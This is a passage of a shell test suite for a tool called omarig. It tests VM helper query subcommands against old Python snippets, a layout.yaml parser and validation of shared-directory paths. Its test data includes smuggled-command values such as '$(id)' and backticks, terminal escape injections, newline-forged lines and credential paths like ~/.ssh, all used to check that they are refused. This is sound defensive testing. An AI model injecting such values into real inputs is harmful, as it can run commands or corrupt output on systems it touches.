  'ps --json') cat '$HQ/ps.json' ;;
  'ps --nodes') cat '$HQ/nodes.json' ;;
esac"
# The Python snippets these subcommands replace, copied from lib/cmd/ before OMARIG-22: the oracles
# of the differential cases.
ORACLE_COUNT='import json, sys
print(sum(1 for r in json.load(sys.stdin) if int(r.get("runningCount") or 0) > 0))'
ORACLE_RIGS='import json, sys
for r in json.load(sys.stdin):
    print(r["name"], r.get("runningCount", 0), r.get("nodeCount", 0), sep="\t")'
ORACLE_SEATS='import json, sys
for e in json.load(sys.stdin).get("entries", []):
    print(e["canonicalSessionName"])'
ORACLE_STATUS='import json,sys
for r in json.load(sys.stdin): print("  ", r["name"], r["status"], str(r.get("runningCount"))+"/"+str(r.get("nodeCount")), "seats running")'
# oracle <program> <file>: the old snippet's stdout for that input (nothing when it failed: the host
# threw a failed answer away, or showed none).
oracle() { python3 -c "$1" <"$2" 2>/dev/null || true; }
# hq <subcommand…>: the helper with --api 1, its stdout only (the exit status in $HQ/rc).
hq() { HOME="$WORK/home" PATH="$WORK/bin:/usr/bin:/bin" python3 -I "$WORK/opt/omarig-vm" --api 1 "$@" 2>/dev/null; echo $? >"$HQ/rc"; }
# Passes if the file (or stdin's copy) is empty.
expect_empty() { if [ ! -s "$2" ]; then PASS=$((PASS + 1)); printf '  ok    %s\n' "$1"; else FAIL=$((FAIL + 1)); printf '  FAIL  %s (not empty: %s)\n' "$1" "$(head -c 200 "$2")"; fi; }
# Model of the menu's and open's checks on seat names (valid_seat and the rig, A10/A21).
host_seats() { grep -E "^[A-Za-z0-9][A-Za-z0-9._-]*@$1\$" | LC_ALL=C sort -u; }
# Model of load_rigs's checks (lib/common.sh): plain names, the counts only when both are whole numbers.
host_rigs() { awk -F '\t' '$1 ~ /^[A-Za-z0-9][A-Za-z0-9._-]*$/ { i = ($2 $3 ~ /^[0-9]+$/) ? $2 " of " $3 : ""; print $1 "|" i }' | LC_ALL=C sort; }
ps3='[{"name":"kernel","status":"running","runningCount":4,"nodeCount":4},{"name":"example-team","status":"running","runningCount":3,"nodeCount":6},{"name":"my-team","status":"stopped","runningCount":0,"nodeCount":2}]'
printf '%s\n' "$ps3" >"$HQ/ps.json"
printf '{"entries":[{"canonicalSessionName":"dev-lead@example-team"},{"canonicalSessionName":"reviewer-a@example-team"}]}\n' >"$HQ/nodes.json"
expect "rig-count: the old snippet's number" "^$(oracle "$ORACLE_COUNT" "$HQ/ps.json")\$" <(hq rig-count)
expect "rig-count: 2 rigs run" '^2$' <(hq rig-count)
# Passes if files $2 and $3 hold the same text; shows the difference otherwise.
same_out() { if [ "$(cat "$2")" = "$(cat "$3")" ]; then PASS=$((PASS + 1)); printf '  ok    %s\n' "$1"; else FAIL=$((FAIL + 1)); printf '  FAIL  %s\n' "$1"; diff "$2" "$3" | head -5; fi; }
oracle "$ORACLE_RIGS" "$HQ/ps.json" >"$HQ/old"; hq rig-list >"$HQ/new"
same_out "rig-list: the old snippet's lines" "$HQ/old" "$HQ/new"
oracle "$ORACLE_SEATS" "$HQ/nodes.json" >"$HQ/old"; hq seat-names example-team >"$HQ/new"
same_out "seat-names: the old snippet's lines" "$HQ/old" "$HQ/new"
expect "seat-names: the rig reaches rig as one argument" '^rig ps --nodes --rig example-team --json --fields canonicalSessionName$' "$CALLS"
oracle "$ORACLE_STATUS" "$HQ/ps.json" >"$HQ/old"
hq rig-status | awk -F '\t' 'NF == 4 {printf "   %s %s %s/%s seats running\n", $1, $2, $3, $4}' >"$HQ/new"
same_out "rig-status: doctor's old lines, once printed by the host" "$HQ/old" "$HQ/new"
expect "rig-status: the fixed shape" '^kernel	running	4	4$' <(hq rig-status)
# Its unmanaged lines (OMARIG-56, A21): rigs neither the team's rigs.yaml nor the example's lists.
[ ! -e "$WORK/home/rigs" ] || mv "$WORK/home/rigs" "$WORK/rigs.keep56"
mkdir -p "$WORK/home/rigs"
printf '%s\n' '[{"name":"kernel","status":"running"},{"name":"example-team","status":"running"},{"name":"my-team","status":"stopped"},{"name":"scratch-team","status":"running"}]' >"$HQ/ps.json"
printf 'version: 1\nrigs:\n  - name: my-team\n    spec: rigs/my-team/rig.yaml\n' >"$WORK/home/rigs/rigs.yaml"
expect "rig-status: an unmanaged line, after the status lines" '^unmanaged	scratch-team$' <(hq rig-status | tail -1)
expect "rig-status: only that one" '^1$' <(hq rig-status | grep -c '^unmanaged')
rm "$WORK/home/rigs/rigs.yaml"
expect "rig-status without rigs.yaml: every rig but the kernel's and the example's" '^unmanaged	my-team,unmanaged	scratch-team,$' <(hq rig-status | grep '^unmanaged' | tr '\n' ',')
for c in 'version: 1\nrigs: []' 'version: 1\nrepos: []' 'version: 1\nrigs:\n  # - name: my-team' ''; do
  printf '%b\n' "$c" >"$WORK/home/rigs/rigs.yaml"
  expect "a rigs.yaml without rigs ($c): every rig but the kernel's and the example's" '^unmanaged	my-team,unmanaged	scratch-team,$' <(hq rig-status | grep '^unmanaged' | tr '\n' ',')
done
for c in 'rigs: [' '- a list' 'version: 1\nrigs: 3'; do
  printf '%b\n' "$c" >"$WORK/home/rigs/rigs.yaml"
  HOME="$WORK/home" PATH="$WORK/bin:/usr/bin:/bin" python3 -I "$WORK/opt/omarig-vm" --api 1 rig-status >"$OUT" 2>&1; echo "exit=$?" >>"$OUT"
  expect "a broken rigs.yaml ($c): the four status lines" '^4$' <(grep -c '^[^	]*	[^	]*	[^	]*	[^	]*$' "$OUT")
  expect "a broken rigs.yaml ($c): exit 0" '^exit=0$'
  expect_not "a broken rigs.yaml ($c): no traceback" 'Traceback'
  expect_not "a broken rigs.yaml ($c): no unmanaged line" '^unmanaged'
done
rm -r "$WORK/home/rigs"
[ ! -e "$WORK/rigs.keep56" ] || mv "$WORK/rigs.keep56" "$WORK/home/rigs"
printf '%s\n' "$ps3" >"$HQ/ps.json"
# Empty answers.
printf '[]\n' >"$HQ/ps.json"; printf '{"entries":[]}\n' >"$HQ/nodes.json"
expect "empty: rig-count 0, as before" '^0$' <(hq rig-count)
expect "empty: rig-list prints nothing, exit 0" '^0$' <(hq rig-list | wc -l; cat "$HQ/rc" >/dev/null)
expect "empty: seat-names prints nothing" '^0$' <(hq seat-names example-team | wc -l)
expect "empty: rig-status prints nothing" '^0$' <(hq rig-status | wc -l)
expect "empty: exit 0" '^0$' "$HQ/rc"
# Broken JSON: nothing on stdout, exit 3, no traceback.
printf '[{"name":' >"$HQ/ps.json"; printf '{"entries": [' >"$HQ/nodes.json"
for c in rig-count rig-list "seat-names example-team" rig-status; do
  # shellcheck disable=SC2086 # the subcommand and its argument, two words
  out=$(hq $c); rc=$(cat "$HQ/rc")
  expect "broken JSON: $c prints nothing and exits 3" '^\|3$' <(printf '%s|%s\n' "$out" "$rc")
done
HOME="$WORK/home" PATH="$WORK/bin:/usr/bin:/bin" python3 -I "$WORK/opt/omarig-vm" --api 1 rig-list >"$OUT" 2>&1
expect_not "broken JSON: no traceback" 'Traceback'
expect "broken JSON: says so in one line" '^omarig-vm: rig ps --json returned no JSON$'
# The daemon down: exit 1 (doctor tells it from a failure by its own daemon check).
printf '%s\n' "$ps3" >"$HQ/ps.json"
for c in rig-count rig-list "seat-names example-team" rig-status; do
  # shellcheck disable=SC2086 # the subcommand and its argument, two words
  out=$(HQ_FAIL=1 hq $c); rc=$(cat "$HQ/rc")
  expect "rig fails: $c prints nothing and exits 1" '^\|1$' <(printf '%s|%s\n' "$out" "$rc")
done
# Hostile values: shell syntax, backticks, a newline, ESC, a five-digit count, 1200 rigs.
python3 - "$HQ" <<'PY'
import json, sys
d = sys.argv[1]
bad = ["$(id)", "`id`", "a\nb", "x\x1b[31m", "dev-lead@example-team\ndev-x@example-team", "ok-team"]
rigs = [{"name": n, "status": "running", "runningCount": 1, "nodeCount": 2} for n in bad]
rigs.append({"name": "big", "status": "running\x1b]0;x\x07", "runningCount": 12345, "nodeCount": 99999})
rigs.append({"name": "many", "status": "running", "runningCount": "3\n4", "nodeCount": 5})
json.dump(rigs, open(d + "/hostile.json", "w"))
json.dump([{"name": "r%d" % i, "status": "running", "runningCount": 1, "nodeCount": 1} for i in range(1200)],
          open(d + "/many.json", "w"))
seats = ["$(id)@example-team", "`id`@example-team", "dev-lead@example-team\ndev-x@example-team",
         "esc\x1b[2J@example-team", "other@other-team", "dev-lead@example-team", "a" * 300 + "@example-team"]
json.dump({"entries": [{"canonicalSessionName": n} for n in seats] + [{"x": 1}, "y"]}, open(d + "/hnodes.json", "w"))
PY
cp "$HQ/hostile.json" "$HQ/ps.json"; cp "$HQ/hnodes.json" "$HQ/nodes.json"
for c in rig-count rig-list rig-status; do
  hq $c >"$HQ/new"
  expect_not "hostile: $c passes no shell syntax, backtick or control byte" '[$`]|'"$(printf '\033')" "$HQ/new"
done
# seat-names leaves the pattern, the rig and repeats to the host, which counts what it skips (R1-2);
# it prints only what can be one line.
hq seat-names example-team >"$HQ/new"
expect_not "hostile: seat-names passes no control byte" "$(printf '\033')" "$HQ/new"
expect "hostile: seat-names, no line over 200 characters" '^0$' <(awk 'length > 200' "$HQ/new" | wc -l)
expect "hostile: seat-names, the names that are one line, nothing split" '^4$' <(wc -l <"$HQ/new")
expect_not "hostile: seat-names, no fragment of a name with a newline" '^dev-x@' "$HQ/new"
expect "hostile: rig-list keeps the plain names only" '^ok-team	1	2$' <(hq rig-list)
expect "hostile: rig-list has no line but the fixed shape" '^0$' <(hq rig-list | grep -cvE '^[A-Za-z0-9][A-Za-z0-9._-]*	([0-9]{1,9}	[0-9]{1,9}|	)$')
expect "hostile: a count it can't read leaves both fields empty" '^many		$' <(hq rig-list)
expect "hostile: rig-status leaves out a status that isn't a word" '^0$' <(hq rig-status | grep -c '^big')
hq seat-names example-team >/dev/null
expect "hostile: seat-names, exit 0 with entries it can't read" '^0$' "$HQ/rc"
expect "hostile: seat-names through the host's check, one valid name of the rig" '^dev-lead@example-team$' <(hq seat-names example-team | host_seats example-team)
# Differential through the host's checks: what the host keeps from the helper is what it kept from
# the old snippet, never more (a name split by a newline gave two names before; now none).
oracle "$ORACLE_SEATS" "$HQ/nodes.json" | host_seats example-team >"$HQ/old"
hq seat-names example-team | host_seats example-team >"$HQ/new"
comm -13 "$HQ/old" "$HQ/new" >"$HQ/more"
expect_empty "differential: seat-names keeps no name the old snippet's host check didn't" "$HQ/more"
expect "differential: and keeps the valid one the old snippet's host check kept" '^dev-lead@example-team$' "$HQ/new"
# The names only: a count with a newline split one rig into two lines before (two names, one of
# them "4"); now that rig keeps its name without counts.
oracle "$ORACLE_RIGS" "$HQ/ps.json" | host_rigs | cut -d '|' -f 1 | LC_ALL=C sort -u >"$HQ/old"
hq rig-list | host_rigs | cut -d '|' -f 1 | LC_ALL=C sort -u >"$HQ/new"
comm -13 "$HQ/old" "$HQ/new" >"$HQ/more"
expect_empty "differential: rig-list keeps no rig the old snippet's host check didn't" "$HQ/more"
cp "$HQ/many.json" "$HQ/ps.json"
expect "1200 rigs: rig-count counts them" '^1200$' <(hq rig-count)
expect "1200 rigs: rig-list, 1200 lines (the host keeps 1000)" '^1200$' <(hq rig-list | wc -l)
oracle "$ORACLE_COUNT" "$HQ/hostile.json" >"$HQ/old"; cp "$HQ/hostile.json" "$HQ/ps.json"
hq rig-count >"$HQ/new"
same_out "differential: rig-count on the hostile rigs, the same as the old snippet (nothing)" "$HQ/old" "$HQ/new"
printf '[{"name":"a","runningCount":"x"}]\n' >"$HQ/ps.json"
expect "differential: a count int() can't read: nothing, as the old snippet" '^\|3$' <(printf '%s|%s\n' "$(hq rig-count)" "$(cat "$HQ/rc")")
oracle "$ORACLE_COUNT" "$HQ/ps.json" >"$HQ/old"
expect_empty "differential: the old snippet printed nothing there either" "$HQ/old"
# The rig argument of seat-names: a plain name, checked before rig runs.
printf '%s\n' "$ps3" >"$HQ/ps.json"
h --api 1 seat-names '$(id)'
expect "seat-names: a rig that isn't a plain name is refused (64, not 2: that is an old helper)" '^exit=64$'
expect_empty "seat-names: rig never runs for it" "$CALLS"
h --api 1 seat-names
expect "seat-names: without a rig, usage" 'usage: omarig-vm seat-names <rig>'
h --api 1 rig-count extra
expect "rig-count: an extra argument is refused" '^exit=64$'
# The API number (AK5).
h --api 1 rig-count
expect "api: the helper's number is accepted" '^2$'
h --api 2 rig-count
expect "api: another number exits 78" '^exit=78$'
expect "api: one line that says what to do" '^omarig-vm: this helper speaks API 1, omarig on the host expects 2: run omarig setup$'
expect "api: nothing else on the line, no count" '^2$' <(wc -l <"$OUT")
h --api x rig-count
expect "api: not a number: usage" '^exit=64$'
h --api 1 rigs-root
expect "api: only the host's queries take it" '^exit=64$'
h rig-count
expect "api: the queries also run without it (by hand in the VM)" '^2$'
h rigs-root
expect "api: old subcommands still work without it" '/rigs$'
grep -q '^HOST_API = 1$' "$WORK/opt/omarig-vm"
expect "api: HOST_API matches the host's VM_HELPER_API" "^readonly VM_HELPER_API=$(sed -n 's/^HOST_API = //p' "$WORK/opt/omarig-vm")\$" "$REPO_ROOT/lib/constants.sh"
rm -f "$WORK/bin/rig"

echo "the host's query layout (OMARIG-51, A36)"
# The team repo in $WORK/home/rigs (kept aside and put back after these cases); the example team
# in $WORK/opt/example is the fallback.
[ ! -e "$WORK/home/rigs" ] || mv "$WORK/home/rigs" "$WORK/rigs.keep"
EX4=(orch-lead@example-team spec-req@example-team dev-impl@example-team dev-review@example-team)
h --api 1 layout example-team "${EX4[@]}"
expect "the example's layout.yaml is valid: tab lead" '^tab	lead	orch-lead@example-team$'
expect "and its split" '^split	orch-lead@example-team	right	spec-req@example-team$'
expect "and tab dev" '^tab	dev	dev-impl@example-team$'
expect "it names the file first" '^file	rigs/example-team/layout.yaml$' <(head -1 "$OUT")
expect_not "no skip or bad for the example's own seats" '^(skip|bad)' "$OUT"
h --api 1 layout example-team orch-lead@example-team dev-impl@example-team new-seat@example-team
expect "a seat of the file the rig lacks: skip" '^skip	spec-req@example-team$'
expect_not "a seat of the rig the file lacks: no line, the host leaves it to the grid" 'new-seat' "$OUT"
expect_not "the split of a skipped seat is gone" '^split' "$OUT"
LR="$WORK/home/rigs/rigs/lt"
mkdir -p "$LR"
printf 'version: 1\nrigs:\n  - name: lt\n    spec: rigs/lt/rig.yaml\n  - name: up\n    spec: ../rig.yaml\n' >"$WORK/home/rigs/rigs.yaml"
h --api 1 layout lt a-b@lt
expect "an entry without layout.yaml: nothing, exit 0" '^exit=0$'
expect "an entry without layout.yaml: no line" '^1$' <(wc -l <"$OUT")
h --api 1 layout up a-b@up
expect "a spec outside the repo: no layout" '^exit=0$'
h --api 1 layout no-rig a-b@no-rig
expect "no entry: nothing, exit 0" '^exit=0$'
# A spec path with a newline would forge lines after `file` (A36): no layout, nothing printed.
NLD="$WORK/home/rigs/x"$'\n'"tab	evil	a-a@nl"
mkdir -p "$NLD"
printf 'version: 1\ntabs:\n  - name: t\n    panes: a-a\n' >"$NLD/layout.yaml"
printf 'version: 1\nrigs:\n  - name: nl\n    spec: "x\\ntab\\tevil\\ta-a@nl/rig.yaml"\n' >"$WORK/home/rigs/rigs.yaml"
h --api 1 layout nl a-a@nl
expect "a newline in the spec path: no line, exit 0" '^exit=0$' <(cat "$OUT")
expect "a newline in the spec path: nothing printed" '^1$' <(wc -l <"$OUT")
rm "$NLD/layout.yaml"; rmdir "$NLD"
printf 'rigs: [\n' >"$WORK/home/rigs/rigs.yaml"
h --api 1 layout example-team "${EX4[@]}"
expect "a broken rigs.yaml is no error: the example team's file" '^tab	lead	' "$OUT"
printf 'version: 1\nrigs:\n  - name: lt\n    spec: rigs/lt/rig.yaml\n' >"$WORK/home/rigs/rigs.yaml"
# lt <file content>: layout.yaml of rig lt, then the query for seats a-a, a-b, a-c.
lt() { printf '%b' "$1" >"$LR/layout.yaml"; h --api 1 layout lt a-a@lt a-b@lt a-c@lt; }
lt 'version: 1\ntabs:\n  - name: t\n    panes: {right: [a-a, {down: [a-b, a-c]}]}\n'
expect "nested: the outer split first" '^split	a-a@lt	right	a-b@lt$' <(sed -n 3p "$OUT")
expect "nested: then the inner one, on the pane of its first seat" '^split	a-b@lt	down	a-c@lt$' <(sed -n 4p "$OUT")
for c in 'format|version: 2\ntabs:\n  - name: t\n    panes: a-a\n' \
  'format|version: 1\ntabs:\n  - name: t\n    panes: a-a\n    size: 3\n' \
  'format|- just a list\n' \
  'format|\xff\xfe\n' \
  'name|version: 1\ntabs:\n  - name: "a b"\n    panes: a-a\n' \
  'name|version: 1\ntabs:\n  - name: "\\e[31m$(id)"\n    panes: a-a\n' \
  'shape|version: 1\ntabs:\n  - name: t\n    panes: {right: [a-a, a-b, a-c]}\n' \
  'shape|version: 1\ntabs:\n  - name: t\n    panes: {left: [a-a, a-b]}\n' \
  'shape|version: 1\ntabs:\n  - name: t\n    panes: [a-a]\n' \
  'seat|version: 1\ntabs:\n  - name: t\n    panes: a-a@lt\n' \
  'seat|version: 1\ntabs:\n  - name: t\n    panes: "$(id)"\n' \
  'duplicate|version: 1\ntabs:\n  - name: t\n    panes: {right: [a-a, a-a]}\n' \
  'duplicate|version: 1\ntabs:\n  - name: t\n    panes: a-a\n  - name: t\n    panes: a-b\n' \
  'size|version: 1\ntabs:\n  - name: t\n    panes: {right: [a, {right: [b, {right: [c, {right: [d, {right: [e, f]}]}]}]}]}\n'; do
  word=${c%%|*}
  bn=$((${bn:-0} + 1))
  lt "${c#*|}"
  printf 'file\trigs/lt/layout.yaml\nbad\t%s\nexit=0\n' "$word" >"$HQ/old"
  same_out "bad $word ($bn): the file, one bad line, exit 0, nothing else" "$HQ/old" "$OUT"
done
lt "version: 1\ntabs:\n$(for i in 1 2 3 4 5 6 7 8 9; do printf '  - name: t%s\\n    panes: s-%s\\n' "$i" "$i"; done)"
expect "nine tabs: bad size" '^bad	size$'
lt "version: 1\ntabs:\n  - name: t\n    panes: {down: [{right: [{right: [s-1, s-2]}, {right: [s-3, s-4]}]}, {right: [{right: [s-5, s-6]}, {right: [s-7, {right: [s-8, s-9]}]}]}]}\n"
expect "nine seats in a tab: bad size" '^bad	size$'
head -c 16385 /dev/zero | tr '\0' '#' >"$LR/layout.yaml"
h --api 1 layout lt a-a@lt
expect "16 KiB + 1: bad size" '^bad	size$'
lt 'version: 1\ntabs:\n  - name: t\n    panes: &a {down: [*a, *a]}\n'
expect "an alias that holds itself (an endless tree): bad size, quickly" '^bad	size$'
lt 'version: 1\ntabs:\n  - name: t\n    panes: &p {right: [a-a, a-b]}\n  - name: u\n    panes: *p\n'
expect "an alias that repeats seats: bad duplicate" '^bad	duplicate$'
rm -f "$LR/layout.yaml"; ln -s "$WORK/opt/example/rigs/example-team/layout.yaml" "$LR/layout.yaml"
h --api 1 layout lt a-a@lt
expect "a symlink: bad unreadable" '^bad	unreadable$'
rm -f "$LR/layout.yaml"; mkdir "$LR/layout.yaml"
h --api 1 layout lt a-a@lt
expect "a directory: bad unreadable" '^bad	unreadable$'
rmdir "$LR/layout.yaml"
lt 'version: 1\ntabs:\n  - name: t\n    panes: "\\e]0;x\\a"\n'
expect_not "hostile content: no escape byte leaves the VM" $'\033|\a' "$OUT"
for a in '$(id)@lt' 'a-a@other' "$(printf 'a-a@lt\nfile\tx')" "$(head -c 300 /dev/zero | tr '\0' a)@lt" 'a b@lt'; do
  h --api 1 layout lt "$a"
  expect "hostile seat argument: usage, 64" '^exit=64$'
done
h --api 1 layout 'l/t' a-a@l/t
expect "a rig with /: usage, 64" '^exit=64$'
h --api 1 layout
expect "no rig: usage" 'usage: omarig-vm layout <rig> <seat@rig>'
h --api 1 rigs-root
expect "the usage line names layout" 'layout <rig> <seat@rig>'
rm -rf "$WORK/home/rigs"
[ ! -e "$WORK/rigs.keep" ] || mv "$WORK/rigs.keep" "$WORK/home/rigs"

echo "vm_shared_dirs (OMARIG-17)"
# A rig stub that also reports team-a as stopped (TEAM_STOPPED=1) or running (TEAM_RUNNING=1) and fails
# set-permissions (SP_FAIL=1). Like OpenRig 0.7.13 outside a seat, set-permissions needs --operator.
stub rig "echo \"rig \$*\" >> '$CALLS'
case \"\$1 \$2\" in
  'ps --json') if [ -n \"\${TEAM_STOPPED:-}\" ]; then echo '[{\"name\":\"kernel\",\"status\":\"running\"},{\"name\":\"team-a\",\"status\":\"stopped\"}]'; elif [ -n \"\${TEAM_RUNNING:-}\" ]; then echo '[{\"name\":\"kernel\",\"status\":\"running\"},{\"name\":\"team-a\",\"status\":\"running\"}]'; else echo '[{\"name\":\"kernel\",\"status\":\"running\"}]'; fi ;;
  'seat set-permissions') [ -z \"\${SP_FAIL:-}\" ] || exit 1
    case \" \$* \" in *' --operator omarig '*) ;; *) echo 'Sender identity is required; pass --operator <address> when running outside a managed seat.' >&2; exit 1 ;; esac ;;
esac
exit 0"
# expect_lit <name> <fixed text> [file]: passes if the text occurs (no regex).
expect_lit() {
  if grep -qF -- "$2" "${3:-$OUT}"; then PASS=$((PASS + 1)); printf '  ok    %s\n' "$1"
  else FAIL=$((FAIL + 1)); printf '  FAIL  %s (no %s)\n' "$1" "$2"; fi
}
# staged <rig>: the staged spec's members as JSON lines: seat, runtime, claude allow/deny, codex envelope.
staged() {
  python3 - "$WORK/home/.local/state/omarig/rigs/$1/rigs/example-team/rig.yaml" <<'PY'
import json, sys, yaml
spec = yaml.safe_load(open(sys.argv[1]))
for pod in spec.get("pods", []):
    for m in pod.get("members", []):
        print(json.dumps({"seat": f"{pod['id']}-{m['id']}", "runtime": m.get("runtime"),
                          "claude": m.get("claude_permissions"), "codex": m.get("codex_permissions")}, sort_keys=True))
PY
}
# shared_rigs <rigs.yaml shared part>: a team repo with the example spec (old cwds) and this list.
shared_rigs() {
  rm -rf "$WORK/home/rigs"
  cp -R "$REPO_ROOT/templates/team-rigs" "$WORK/home/rigs"
  old_cwds
  printf 'version: 1\n%s\nrigs:\n  - name: team-a\n    spec: rigs/example-team/rig.yaml\n' "$1" >"$WORK/home/rigs/rigs.yaml"
  rm -rf "$WORK/home/.local/state/omarig"
}
# shared_rigs_keep <vm_shared_dirs yaml>: a new list for the same team; the state and the staged copy stay.
shared_rigs_keep() {
  printf 'version: 1\n%s\nrigs:\n  - name: team-a\n    spec: rigs/example-team/rig.yaml\n' "$1" >"$WORK/home/rigs/rigs.yaml"
}
mkdir -p "$WORK/home/work/specs" "$WORK/home/work/reviews"

echo "  validation: each bad entry stops before anything runs, names the entry, echoes no value"
# bad_entry <name> <entry yaml> <pattern>: a rigs.yaml with one bad entry stops rigs-up before anything starts,
# with a message that matches the pattern, no traceback, and no value echoed back.
bad_entry() {
  shared_rigs "vm_shared_dirs:
$2"
  h rigs-up
  expect "$1" "$3"
  expect_not "$1: no traceback" 'Traceback'
  expect_not "$1: nothing started" '^rig up' "$CALLS"
  expect_not "$1: no value echoed" '[$][(]id[)]' "$OUT"
  expect_not "$1: no ESC echoed" "$(printf '\033')" "$OUT"
}
bad_entry "relative path refused" "  - path: work/specs" 'entry 1: the path must start with ~/'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "a .. refused" "  - path: ~/work/../x" 'no `\.\.`'
bad_entry "/ refused" "  - path: /" 'write the path plainly'
bad_entry "/etc refused" "  - path: /etc" 'strictly below your home directory'
bad_entry "/tmp refused" "  - path: /tmp/x" 'strictly below your home directory'
bad_entry "home itself refused" "  - path: $WORK/home" 'strictly below your home directory'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "~/.ssh refused" "  - path: ~/.ssh" 'no part of the path may start with'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "a dot directory below home refused" "  - path: ~/work/.hidden" 'no part of the path may start with'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "the team repo refused" "  - path: ~/rigs" 'overlaps the team repo'
mkdir -p "$WORK/home/.ssh" && ln -sfn "$WORK/home/.ssh" "$WORK/home/work/sshlink"
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "a symlink to a dot directory refused" "  - path: ~/work/sshlink" 'reached through a dot directory'
bad_entry "a space refused" "  - path: \"~/work/my specs\"" 'may use only letters, digits'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "a ) refused" "  - path: ~/work/a)b" 'may use only letters, digits'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "a * refused" "  - path: ~/work/*" 'may use only letters, digits'
bad_entry "a newline refused" "  - path: \"~/work/a\\nb\"" 'may use only letters, digits'
bad_entry "an ESC refused, not echoed" "  - path: \"~/work/a\\e[31m\"" 'may use only letters, digits'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "201 characters refused" "  - path: ~/$(printf 'a%.0s' $(seq 1 200))" 'at most 200 characters'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "an unknown access refused" "  - path: ~/work/specs
    access: write" 'access must be `read`'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "a typo key refused" "  - path: ~/work/specs
    acess: read" 'unknown key'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "a string entry refused" "  - ~/work/specs" 'must be a mapping'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "a duplicate refused" "  - path: ~/work/specs
  - path: $WORK/home/work/specs" 'name the same directory'
shared_rigs "vm_shared_dirs: ~/work/specs"
h rigs-up
expect "vm_shared_dirs that isn't a list: refused" 'vm_shared_dirs:` must be a list'
shared_rigs "vm_shared_dirs:
$(for i in $(seq 1 17); do printf '  - path: ~/work/d%s\n' "$i"; done)"
h rigs-up
expect "17 entries: refused" 'at most 16 entries'
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write"
h rigs-up
expect_not "a good entry: no vm_shared_dirs error" 'vm_shared_dirs' "$OUT"

echo "  shared directories: created when missing, kept when there, one message when they can't be created"
# Missing: omarig creates it owner-only, before any rig call, and the run goes on.
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
  - path: ~/work/new-dir"
h rigs-up
expect "missing directory: created, with a message" 'vm_shared_dirs: created .*new-dir'
if [ -d "$WORK/home/work/new-dir" ] && [ "$(stat -c %a "$WORK/home/work/new-dir")" = 700 ]; then
  PASS=$((PASS + 1)); echo "  ok    missing directory: exists with mode 700"
else FAIL=$((FAIL + 1)); echo "  FAIL  missing directory: exists with mode 700"; fi
expect_not "missing directory: no error" "can't create|exists and is not a directory"
# Second run: nothing is created again.
h rigs-up
expect_not "created directory: a second run creates nothing" 'vm_shared_dirs: created'
# Existing with its own content and mode: left exactly as it is.
shared_rigs "vm_shared_dirs:
  - path: ~/work/kept"
mkdir -p "$WORK/home/work/kept" && echo keep >"$WORK/home/work/kept/marker" && chmod 755 "$WORK/home/work/kept"
h rigs-up
expect_not "existing directory: not reported as created" 'vm_shared_dirs: created'
if [ -f "$WORK/home/work/kept/marker" ] && [ "$(stat -c %a "$WORK/home/work/kept")" = 755 ]; then
  PASS=$((PASS + 1)); echo "  ok    existing directory: content and mode kept"
else FAIL=$((FAIL + 1)); echo "  FAIL  existing directory: content and mode kept"; fi
# Not creatable: an ancestor is a file. One message, no traceback, no rig call.
shared_rigs "vm_shared_dirs:
  - path: ~/work/blocker/sub"
echo x >"$WORK/home/work/blocker"
h rigs-up
expect "not creatable: one message that names the fix" "can't create .*blocker/sub.*Use a path inside your home directory"
expect_not "not creatable: no traceback" 'Traceback'
expect_not "not creatable: no rig is called" '^rig ' "$CALLS"
# The path itself is a file.
shared_rigs "vm_shared_dirs:
  - path: ~/work/afile"
echo x >"$WORK/home/work/afile"
h rigs-up
expect "a file at the path: one message" 'vm_shared_dirs: .*afile exists and is not a directory'
expect_not "a file at the path: no traceback" 'Traceback'
expect_not "a file at the path: no rig is called" '^rig ' "$CALLS"

# A dangling symlink at the path: realpath resolves it first, so its target is created and the link is kept.
shared_rigs "vm_shared_dirs:
  - path: ~/work/dangling"
ln -s "$WORK/home/work/nowhere" "$WORK/home/work/dangling"
h rigs-up
expect "dangling symlink: the resolved target is created, and the message names it" 'vm_shared_dirs: created .*/work/nowhere'
if [ -d "$WORK/home/work/nowhere" ] && [ "$(stat -c %a "$WORK/home/work/nowhere")" = 700 ] && [ -L "$WORK/home/work/dangling" ]; then
  PASS=$((PASS + 1)); echo "  ok    dangling symlink: target exists with mode 700, the link is kept"
else FAIL=$((FAIL + 1)); echo "  FAIL  dangling symlink: target exists with mode 700, the link is kept"; fi
# Order: the shared directory exists before the tools are installed (and before the clones, see below).
shared_rigs "repos:
  - name: order-repo
tools:
  - go@1.23.4
vm_shared_dirs:
  - path: ~/work/order-dir"
stub mise "echo \"mise \$* dir=\$( [ -d '$WORK/home/work/order-dir' ] && echo yes || echo no)\" >> '$CALLS'"
# git passes through to the real git; the log line says whether the directory existed at that call.
stub git "echo \"git \$1 dir=\$( [ -d '$WORK/home/work/order-dir' ] && echo yes || echo no)\" >> '$CALLS'
exec /usr/bin/git \"\$@\""
rm -rf "$WORK/home/work/order-repo"
h rigs-up
expect "order: the shared directory exists when the tools are installed" '^mise use .* dir=yes$' "$CALLS"
expect "order: the shared directory exists when the first clone or init runs" '^git [a-z-]* dir=yes$' "$CALLS"
expect_not "order: no git call before the shared directory exists" '^git [a-z-]* dir=no$' "$CALLS"
stub mise "echo \"mise \$*\" >> '$CALLS'"
rm -f "$WORK/bin/git"

# notes_check <staged example-team dir>: every Claude or Codex seat has a note beside the spec and a startup
# entry for it, with its directories and access; other runtimes have neither. Prints one line.
notes_check() {
  python3 - "$1" <<'PY'
import os, sys, yaml
root = sys.argv[1]
